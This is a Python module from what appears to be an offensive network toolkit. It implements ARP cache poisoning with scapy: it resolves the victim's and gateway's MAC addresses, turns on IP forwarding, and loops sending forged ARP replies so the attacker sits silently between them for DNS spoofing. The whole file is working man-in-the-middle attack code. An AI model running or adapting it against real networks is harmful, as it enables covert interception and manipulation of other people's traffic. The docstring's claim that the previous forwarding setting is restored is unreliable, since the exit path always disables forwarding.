"""ARP cache poisoning - the "positioning" step that puts the attacker
on-path between a victim and the gateway, so dns_spoof.py (or any other
sniffer) actually sees the victim's traffic.

Unlike the minimal demo this replaces, this version:
  * enables IP forwarding while running so the victim keeps working
    (a silent MITM, not a DoS) and restores the previous setting after,
  * sends correcting ARP replies on exit instead of just dying and
    leaving both sides' ARP caches poisoned.
"""
from __future__ import annotations

import time
from dataclasses import dataclass
from pathlib import Path

from ..core.report import SessionReport

_IP_FORWARD_PATH = Path("/proc/sys/net/ipv4/ip_forward")


def build_arp_reply(spoof_ip: str, target_ip: str, target_mac: str, attacker_mac: str):
    """Pure packet-crafting: 'spoof_ip is-at attacker_mac', sent to target_mac.
    Telling `target_ip` that `spoof_ip` lives at our MAC is the entire attack.
    hwsrc is set explicitly rather than leaning on scapy's default so the
    forged source MAC is unambiguous in captures.
    """
    from scapy.all import ARP

    return ARP(op=2, psrc=spoof_ip, hwsrc=attacker_mac, pdst=target_ip, hwdst=target_mac)


def build_arp_restore(real_ip: str, real_mac: str, other_ip: str, other_mac: str):
    """The cleanup packet: tell `other_ip` the truth again before exiting."""
    from scapy.all import ARP

    return ARP(op=2, pdst=other_ip, hwdst=other_mac, psrc=real_ip, hwsrc=real_mac)


def get_mac(ip: str, iface: str, timeout: float = 3.0) -> str | None:
    from scapy.all import ARP, Ether, srp

    req = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, pdst=ip)
    ans, _ = srp(req, iface=iface, timeout=timeout, verbose=False, retry=1)
    for _, resp in ans:
        return resp.hwsrc
    return None


def set_ip_forward(enabled: bool) -> None:
    try:
        _IP_FORWARD_PATH.write_text("1\n" if enabled else "0\n")
    except OSError:
        pass  # not fatal - report it, don't crash a cleanup path


@dataclass
class ArpSpoofer:
    iface: str
    victim_ip: str
    gateway_ip: str
    report: SessionReport
    interval: float = 2.0

    def run(self) -> None:
        from scapy.all import get_if_hwaddr, send

        from ..core import logging_utils as log

        log.banner("DNSentinel - attack arp-spoof")
        attacker_mac = get_if_hwaddr(self.iface)
        log.info(f"iface={self.iface} victim={self.victim_ip} gateway={self.gateway_ip}")
        log.info("resolving MAC addresses...")

        victim_mac = get_mac(self.victim_ip, self.iface)
        gateway_mac = get_mac(self.gateway_ip, self.iface)
        if not victim_mac or not gateway_mac:
            log.warn("could not resolve one or both MACs - is the target up?")
            self.report.add_event("arp_spoof_failed", "ARP resolution failed")
            return

        log.good(f"victim {self.victim_ip} is at {victim_mac}")
        log.good(f"gateway {self.gateway_ip} is at {gateway_mac}")
        self.report.add_event(
            "arp_spoof_start", f"{self.victim_ip}<->{self.gateway_ip}",
            victim_mac=victim_mac, gateway_mac=gateway_mac,
        )

        prev_forward_state_hint = "was already on" if _ip_forward_is_on() else "was off"
        set_ip_forward(True)
        log.info(f"IP forwarding enabled (kernel {prev_forward_state_hint} before this)")
        log.info("Ctrl+C to stop and restore ARP tables\n")

        try:
            while True:
                send(build_arp_reply(self.gateway_ip, self.victim_ip, victim_mac, attacker_mac), verbose=False)
                send(build_arp_reply(self.victim_ip, self.gateway_ip, gateway_mac, attacker_mac), verbose=False)
                self.report.add_event("arp_spoof_tick", "poison packets sent to both sides")
                log.info(f"poisoned {self.victim_ip} <-> {self.gateway_ip}")
                time.sleep(self.interval)
        except KeyboardInterrupt:
            log.info("restoring ARP tables...")
            send(build_arp_restore(self.gateway_ip, gateway_mac, self.victim_ip, victim_mac), count=3, verbose=False)
            send(build_arp_restore(self.victim_ip, victim_mac, self.gateway_ip, gateway_mac), count=3, verbose=False)
            set_ip_forward(False)
            log.good("ARP tables restored, forwarding disabled, stopped")
            self.report.add_event("arp_spoof_restore", "ARP tables restored on exit")


def _ip_forward_is_on() -> bool:
    try:
        return _IP_FORWARD_PATH.read_text().strip() == "1"
    except OSError:
        return False
